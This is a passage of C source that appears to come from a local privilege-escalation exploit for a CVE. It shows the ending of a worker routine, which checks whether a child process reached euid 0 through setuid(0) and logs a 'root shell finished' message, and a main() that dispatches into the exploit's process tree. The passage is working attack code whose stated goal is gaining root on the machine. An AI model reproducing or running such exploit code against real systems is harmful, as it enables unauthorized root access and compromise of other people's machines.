        struct pollfd pf = { .fd = st_fd, .events = POLLIN };
        ssize_t rn = -1;

        if (poll(&pf, 1, 10000) > 0)
            rn = read(st_fd, &rep, sizeof(rep));
        close(st_fd);
        if (rn == (ssize_t)sizeof(rep) && rep.magic == CHILD_MAGIC) {
            logf("[+] child report uid=%d euid=%d setuid(0)=%d errno=%d resuid=%d/%d/%d\n",
                   rep.uid, rep.euid, rep.setuid_ret, rep.setuid_errno,
                   rep.ruid, rep.reuid, rep.rsuid);
            if (rep.setuid_ret != 0 || rep.reuid != 0)
                logf("[!] child did not reach euid 0\n");
        } else {
            logf("[!] child report missing (n=%zd)\n", rn);
        }
    }

    {
        int st = 0;

        if (waitpid(C, &st, 0) == C)
            logf("[+] child exit status=%#x\n", st);
    }
    if (g_held)
        park_forever("root shell finished; failed-plant zombies are held");
    logf("[+] done\n");
    return 0;
}

int main(int argc, char **argv)
{
    cve_lifecycle_ignore_signals();
    /* trace-ids exec probe fast exit. */
    if (argc > 1 && argv[1] && !strcmp(argv[1], "--exec-ok"))
        _exit(0);
    /*
     * The exec'd wait child and the empty-argv exec helper must not create a
     * keeper: they are themselves part of the exploit's process tree.
     */
    if (argc > 1 && !strcmp(argv[1], "wait"))
        return uid0_worker_main(argc, argv);
    if (argc > 0 && argv[0] && argv[0][0] == '\0')
        return uid0_worker_main(argc, argv);
    return cve_lifecycle_supervise(uid0_worker_main, argc, argv);
}
